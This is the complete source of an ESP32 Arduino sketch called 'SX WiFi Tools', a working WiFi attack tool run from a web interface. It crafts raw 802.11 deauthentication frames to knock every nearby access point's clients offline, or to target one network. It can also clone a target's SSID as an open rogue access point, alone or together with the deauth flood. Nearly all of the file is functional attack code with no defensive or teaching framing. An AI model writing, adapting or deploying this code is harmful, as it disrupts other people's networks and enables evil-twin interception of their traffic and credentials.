#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <esp_wifi.h>
#include <ESPmDNS.h>

#define MAX_NETWORKS  30
#define AP_SSID       "SX-WiFi-Tools"
#define AP_PASS       "sxcyber123"
#define AP_CHANNEL    1

uint8_t deauth_frame[26] = {
  0xC0, 0x00,
  0x00, 0x00,
  0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00,
  0x07, 0x00
};

struct Network {
  String ssid;
  uint8_t bssid[6];
  int32_t rssi;
  uint8_t channel;
  String enc;
};

Network networks[MAX_NETWORKS];
int networkCount = 0;
int selectedNetwork = -1;
int cloneCount = 5;

bool runningJammer = false;
bool runningDeauth = false;
bool runningClone = false;
bool runningCombined = false;

unsigned long lastDeauthTime = 0;
String statusLog = "";

WebServer server(80);

void logStatus(String msg) {
  statusLog = "[" + String(millis() / 1000) + "s] " + msg + "\n" + statusLog;
  if (statusLog.length() > 3000) statusLog = statusLog.substring(0, 3000);
  Serial.println(msg);
}

void sendDeauthFrame(uint8_t* bssid, uint8_t ch) {
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  memcpy(&deauth_frame[4], "\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  memcpy(&deauth_frame[10], bssid, 6);
  memcpy(&deauth_frame[16], bssid, 6);
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame, sizeof(deauth_frame), false);
  deauth_frame[4] = bssid[0]; deauth_frame[5] = bssid[1];
  deauth_frame[6] = bssid[2]; deauth_frame[7] = bssid[3];
  deauth_frame[8] = bssid[4]; deauth_frame[9] = bssid[5];
  memcpy(&deauth_frame[10], "\xFF\xFF\xFF\xFF\xFF\xFF", 6);
  esp_wifi_80211_tx(WIFI_IF_AP, deauth_frame, sizeof(deauth_frame), false);
}

void doJammerAll() {
  for (int i = 0; i < networkCount; i++) {
    for (int j = 0; j < 5; j++) {
      sendDeauthFrame(networks[i].bssid, networks[i].channel);
    }
  }
}

void doDeauthTarget() {
  if (selectedNetwork < 0) return;
  for (int j = 0; j < 10; j++) {
    sendDeauthFrame(networks[selectedNetwork].bssid, networks[selectedNetwork].channel);
  }
}

void doScan() {
  WiFi.mode(WIFI_MODE_APSTA);
  WiFi.disconnect();
  delay(100);
  int found = WiFi.scanNetworks(false, true);
  networkCount = min(found, MAX_NETWORKS);
  for (int i = 0; i < networkCount; i++) {
    networks[i].ssid = WiFi.SSID(i);
    uint8_t* b = WiFi.BSSID(i);
    memcpy(networks[i].bssid, b, 6);
    networks[i].rssi = WiFi.RSSI(i);
    networks[i].channel = WiFi.channel(i);
    wifi_auth_mode_t auth = WiFi.encryptionType(i);
    networks[i].enc = (auth == WIFI_AUTH_OPEN)   ? "Open" :
                      (auth == WIFI_AUTH_WEP)    ? "WEP"  :
                      (auth == WIFI_AUTH_WPA_PSK) ? "WPA"  :
                      (auth == WIFI_AUTH_WPA2_PSK) ? "WPA2" :
                      (auth == WIFI_AUTH_WPA3_PSK) ? "WPA3" : "?";
  }
  WiFi.scanDelete();
  WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL);
  logStatus("Scan done: " + String(networkCount) + " networks found");
}

String bssidToStr(uint8_t* b) {
  char buf[18];
  snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
    b[0], b[1], b[2], b[3], b[4], b[5]);
  return String(buf);
}

String encBadge(String enc) {
  if (enc == "Open") return "<span style='color:#ff4444'>Open</span>";
  if (enc == "WEP")  return "<span style='color:#ffaa00'>WEP</span>";
  if (enc == "WPA3") return "<span style='color:#00aaff'>WPA3</span>";
  return "<span style='color:#44ff88'>" + enc + "</span>";
}

String buildPage(String content) {
  String html = R"rawhtml(<!DOCTYPE html>
<html>
<head>
<meta charset='UTF-8'>
<meta name='viewport' content='width=device-width,initial-scale=1'>
<title>SX WiFi Tools — ESP32</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;}
body{background:#08080f;color:#dde0e8;font-family:'Courier New',monospace;min-height:100vh;}
.hdr{background:linear-gradient(135deg,#12122a,#1a1a3e);padding:14px 20px;border-bottom:2px solid #00ff88;display:flex;align-items:center;justify-content:space-between;}
.logo{color:#00ff88;font-size:1.3em;font-weight:bold;letter-spacing:2px;}
.sub{color:#555;font-size:0.72em;margin-top:2px;}
.nav{display:flex;gap:6px;flex-wrap:wrap;padding:10px 20px;background:#0c0c1e;border-bottom:1px solid #161630;}
.nav a{color:#00aaff;text-decoration:none;padding:5px 12px;border:1px solid #00aaff33;border-radius:4px;font-size:0.82em;}
.nav a:hover{background:#00aaff22;border-color:#00aaff;}
.wrap{max-width:960px;margin:0 auto;padding:18px;}
.card{background:#0f0f24;border:1px solid #181838;border-radius:8px;padding:18px;margin-bottom:14px;}
.ct{color:#00ff88;font-size:0.95em;font-weight:bold;margin-bottom:12px;border-bottom:1px solid #181838;padding-bottom:7px;letter-spacing:1px;}
table{width:100%;border-collapse:collapse;}
th{color:#00aaff;text-align:left;padding:7px 10px;border-bottom:2px solid #181838;font-size:0.78em;}
td{padding:6px 10px;border-bottom:1px solid #111128;font-size:0.80em;}
tr:hover td{background:#0c0c20;}
.btn{display:inline-block;padding:6px 14px;border-radius:4px;border:none;cursor:pointer;font-family:inherit;font-size:0.80em;font-weight:bold;text-decoration:none;}
.g{background:#00ff88;color:#000;}.g:hover{background:#00cc66;}
.r{background:#ff3344;color:#fff;}.r:hover{background:#cc2233;}
.b{background:#0066ff;color:#fff;}.b:hover{background:#0044cc;}
.y{background:#ffaa00;color:#000;}.y:hover{background:#cc8800;}
.p{background:#8833ff;color:#fff;}.p:hover{background:#6611cc;}
.log{background:#04040e;border:1px solid #181838;border-radius:4px;padding:10px;font-size:0.76em;line-height:1.6;max-height:220px;overflow-y:auto;white-space:pre-wrap;color:#88ff88;}
.br{background:#00ff8822;color:#00ff88;border:1px solid #00ff8844;padding:2px 9px;border-radius:12px;font-size:0.74em;}
.bs{background:#ff333322;color:#ff4444;border:1px solid #ff444444;padding:2px 9px;border-radius:12px;font-size:0.74em;}
.ir{display:flex;gap:12px;flex-wrap:wrap;margin-bottom:12px;}
.ii{background:#0c0c1e;border:1px solid #181838;border-radius:4px;padding:9px 14px;text-align:center;}
.il{color:#555;font-size:0.68em;margin-bottom:3px;}
.iv{color:#00ff88;font-size:1.05em;font-weight:bold;}
select,input[type=number]{background:#0c0c1e;border:1px solid #181838;color:#dde0e8;padding:5px 9px;border-radius:4px;font-family:inherit;font-size:0.82em;}
.sel-row{background:#001a0d !important;}
.rbar{display:inline-block;height:7px;border-radius:2px;background:#00ff88;vertical-align:middle;}
</style>
</head>
<body>
<div class='hdr'>
  <div><div class='logo'>⚡ SX WiFi Tools</div><div class='sub'>SX Ardu Cyber — ESP32 Edition</div></div>
  <div>)rawhtml";

  String mode = "IDLE";
  String mc = "bs";
  if (runningJammer)  { mode = "JAMMER";   mc = "br"; }
  if (runningCombined){ mode = "COMBINED"; mc = "br"; }
  if (runningDeauth)  { mode = "DEAUTH";   mc = "br"; }
  if (runningClone)   { mode = "CLONE";    mc = "br"; }

  html += "<span class='" + mc + "'>" + mode + "</span>";
  html += R"rawhtml(</div></div>
<div class='nav'>
  <a href='/'>Home</a>
  <a href='/scan'>Scan</a>
  <a href='/networks'>Networks</a>
  <a href='/attack'>Attack</a>
  <a href='/status'>Status</a>
  <a href='/stop'>⬛ STOP ALL</a>
</div>
<div class='wrap'>)rawhtml";
  html += content;
  html += "</div></body></html>";
  return html;
}

void handleRoot() {
  String c = "<div class='card'><div class='ct'>SYSTEM STATUS</div><div class='ir'>";
  c += "<div class='ii'><div class='il'>Networks</div><div class='iv'>" + String(networkCount) + "</div></div>";
  c += "<div class='ii'><div class='il'>Target</div><div class='iv'>" + (selectedNetwork >= 0 ? networks[selectedNetwork].ssid : "None") + "</div></div>";
  c += "<div class='ii'><div class='il'>Clone Count</div><div class='iv'>" + String(cloneCount) + "</div></div>";
  c += "<div class='ii'><div class='il'>Uptime</div><div class='iv'>" + String(millis()/1000) + "s</div></div>";
  c += "</div></div>";
  c += "<div class='card'><div class='ct'>QUICK ACTIONS</div>";
  c += "<a href='/scan' class='btn b'>🔍 Scan</a> ";
  c += "<a href='/attack?mode=jammer' class='btn r'>💥 Jammer All</a> ";
  c += "<a href='/attack' class='btn y'>🎯 Attack Panel</a> ";
  c += "<a href='/stop' class='btn g'>⬛ Stop All</a></div>";
  c += "<div class='card'><div class='ct'>LOG</div><div class='log'>" + statusLog + "</div></div>";
  server.send(200, "text/html", buildPage(c));
}

void handleScan() {
  doScan();
  server.sendHeader("Location", "/networks");
  server.send(302);
}

void handleNetworks() {
  String c = "<div class='card'><div class='ct'>NETWORKS (" + String(networkCount) + ")</div>";
  if (networkCount == 0) {
    c += "<a href='/scan' class='btn b'>Scan Now</a>";
  } else {
    c += "<table><tr><th>#</th><th>SSID</th><th>BSSID</th><th>CH</th><th>RSSI</th><th>ENC</th><th>ACTION</th></tr>";
    for (int i = 0; i < networkCount; i++) {
      bool sel = (i == selectedNetwork);
      c += "<tr" + String(sel ? " class='sel-row'" : "") + ">";
      c += "<td>" + String(i + 1) + "</td>";
      c += "<td>" + networks[i].ssid + (sel ? " ◀" : "") + "</td>";
      c += "<td style='font-size:0.72em'>" + bssidToStr(networks[i].bssid) + "</td>";
      c += "<td>" + String(networks[i].channel) + "</td>";
      int bw = map(networks[i].rssi, -100, -30, 2, 50);
      bw = constrain(bw, 2, 50);
      c += "<td><span class='rbar' style='width:" + String(bw) + "px'></span> " + String(networks[i].rssi) + "</td>";
      c += "<td>" + encBadge(networks[i].enc) + "</td>";
      c += "<td><a href='/select?id=" + String(i) + "' class='btn g'>Select</a></td>";
      c += "</tr>";
    }
    c += "</table>";
  }
  c += "</div><div class='card'><div class='ct'>ACTIONS</div>";
  c += "<a href='/scan' class='btn b'>🔄 Re-Scan</a></div>";
  server.send(200, "text/html", buildPage(c));
}

void handleSelect() {
  if (server.hasArg("id")) {
    int id = server.arg("id").toInt();
    if (id >= 0 && id < networkCount) {
      selectedNetwork = id;
      logStatus("Target: " + networks[id].ssid + " [" + bssidToStr(networks[id].bssid) + "] CH" + String(networks[id].channel));
    }
  }
  server.sendHeader("Location", "/networks");
  server.send(302);
}

void handleAttack() {
  if (server.hasArg("mode")) {
    String mode = server.arg("mode");

    if (mode == "jammer") {
      WiFi.mode(WIFI_MODE_APSTA);
      WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL);
      runningJammer = true; runningDeauth = false;
      runningClone = false; runningCombined = false;
      logStatus("JAMMER ALL started — " + String(networkCount) + " targets");
      server.sendHeader("Location", "/"); server.send(302); return;
    }
    if (mode == "deauth") {
      if (selectedNetwork < 0) { server.sendHeader("Location", "/networks"); server.send(302); return; }
      WiFi.mode(WIFI_MODE_APSTA);
      WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL);
      runningDeauth = true; runningJammer = false;
      runningClone = false; runningCombined = false;
      logStatus("DEAUTH started: " + networks[selectedNetwork].ssid);
      server.sendHeader("Location", "/"); server.send(302); return;
    }
    if (mode == "clone") {
      if (selectedNetwork < 0) { server.sendHeader("Location", "/networks"); server.send(302); return; }
      if (server.hasArg("count")) cloneCount = constrain(server.arg("count").toInt(), 1, 20);
      WiFi.mode(WIFI_MODE_AP);
      WiFi.softAP(networks[selectedNetwork].ssid.c_str(), nullptr, networks[selectedNetwork].channel, 0);
      runningClone = true; runningJammer = false;
      runningDeauth = false; runningCombined = false;
      logStatus("CLONE started: " + networks[selectedNetwork].ssid);
      server.sendHeader("Location", "/"); server.send(302); return;
    }
    if (mode == "combined") {
      if (selectedNetwork < 0) { server.sendHeader("Location", "/networks"); server.send(302); return; }
      if (server.hasArg("count")) cloneCount = constrain(server.arg("count").toInt(), 1, 20);
      WiFi.mode(WIFI_MODE_APSTA);
      WiFi.softAP(networks[selectedNetwork].ssid.c_str(), nullptr, networks[selectedNetwork].channel, 0);
      runningCombined = true; runningJammer = false;
      runningDeauth = false; runningClone = false;
      logStatus("COMBINED: deauth + clone " + networks[selectedNetwork].ssid);
      server.sendHeader("Location", "/"); server.send(302); return;
    }
  }

  String tgt = (selectedNetwork >= 0) ? networks[selectedNetwork].ssid : "<span style='color:#ff4444'>Not selected</span>";
  String c = "<div class='card'><div class='ct'>ATTACK PANEL</div><p>Target: <b>" + tgt + "</b></p></div>";

  c += "<div class='card'><div class='ct'>1 — JAMMER ALL</div><p>Deauths every discovered AP simultaneously.</p><br>";
  c += "<a href='/attack?mode=jammer' class='btn r'>💥 START JAMMER</a></div>";

  c += "<div class='card'><div class='ct'>2 — DEAUTH TARGET</div><p>Continuously deauths selected AP's clients.</p><br>";
  c += "<a href='/attack?mode=deauth' class='btn r'>🎯 START DEAUTH</a></div>";

  c += "<div class='card'><div class='ct'>3 — CLONE AP</div><p>Creates cloned copies of target SSID.</p><br>";
  c += "<form action='/attack' method='get'><input type='hidden' name='mode' value='clone'>";
  c += "Clone count: <input type='number' name='count' value='" + String(cloneCount) + "' min='1' max='20'> ";
  c += "<button type='submit' class='btn y'>📡 START CLONE</button></form></div>";

  c += "<div class='card'><div class='ct'>4 — COMBINED MODE</div><p>Deauth target + clone its SSID simultaneously.</p><br>";
  c += "<form action='/attack' method='get'><input type='hidden' name='mode' value='combined'>";
  c += "Clone count: <input type='number' name='count' value='" + String(cloneCount) + "' min='1' max='20'> ";
  c += "<button type='submit' class='btn p'>⚡ START COMBINED</button></form></div>";

  server.send(200, "text/html", buildPage(c));
}

void handleStop() {
  runningJammer = false; runningDeauth = false;
  runningClone = false; runningCombined = false;
  WiFi.softAPdisconnect(false);
  WiFi.mode(WIFI_MODE_AP);
  WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL);
  logStatus("ALL OPERATIONS STOPPED");
  server.sendHeader("Location", "/");
  server.send(302);
}

void handleStatus() {
  String c = "<meta http-equiv='refresh' content='3'>";
  c += "<div class='card'><div class='ct'>LIVE STATUS</div><div class='ir'>";

  auto badge = [](bool on, const char* label) -> String {
    return String("<div class='ii'><div class='il'>") + label +
           "</div><div class='iv'><span class='" +
           (on ? "br'>ON" : "bs'>OFF") + "</span></div></div>";
  };

  c += badge(runningJammer,   "Jammer All");
  c += badge(runningDeauth,   "Deauth Target");
  c += badge(runningClone,    "Clone AP");
  c += badge(runningCombined, "Combined");
  c += "</div>";
  c += "<div class='ct' style='margin-top:14px'>LOG</div>";
  c += "<div class='log'>" + statusLog + "</div></div>";
  server.send(200, "text/html", buildPage(c));
}

void setup() {
  Serial.begin(115200);
  Serial.println("\n[SX WiFi Tools ESP32 WebUI] Starting...");

  WiFi.mode(WIFI_MODE_AP);
  WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL);

  IPAddress ip = WiFi.softAPIP();
  Serial.println("SSID: " + String(AP_SSID));
  Serial.println("PASS: " + String(AP_PASS));
  Serial.println("URL:  http://" + ip.toString());

  MDNS.begin("sx-wifi");

  server.on("/",         handleRoot);
  server.on("/scan",     handleScan);
  server.on("/networks", handleNetworks);
  server.on("/select",   handleSelect);
  server.on("/attack",   handleAttack);
  server.on("/stop",     handleStop);
  server.on("/status",   handleStatus);
  server.begin();

  logStatus("SX WiFi Tools ESP32 WebUI started");
  logStatus("AP: " + String(AP_SSID) + " | IP: " + ip.toString());
}

void loop() {
  server.handleClient();

  if (millis() - lastDeauthTime > 100) {
    if (runningJammer)                             doJammerAll();
    if (runningDeauth && selectedNetwork >= 0)     doDeauthTarget();
    if (runningCombined && selectedNetwork >= 0)   doDeauthTarget();
    lastDeauthTime = millis();
  }

  delay(5);
}
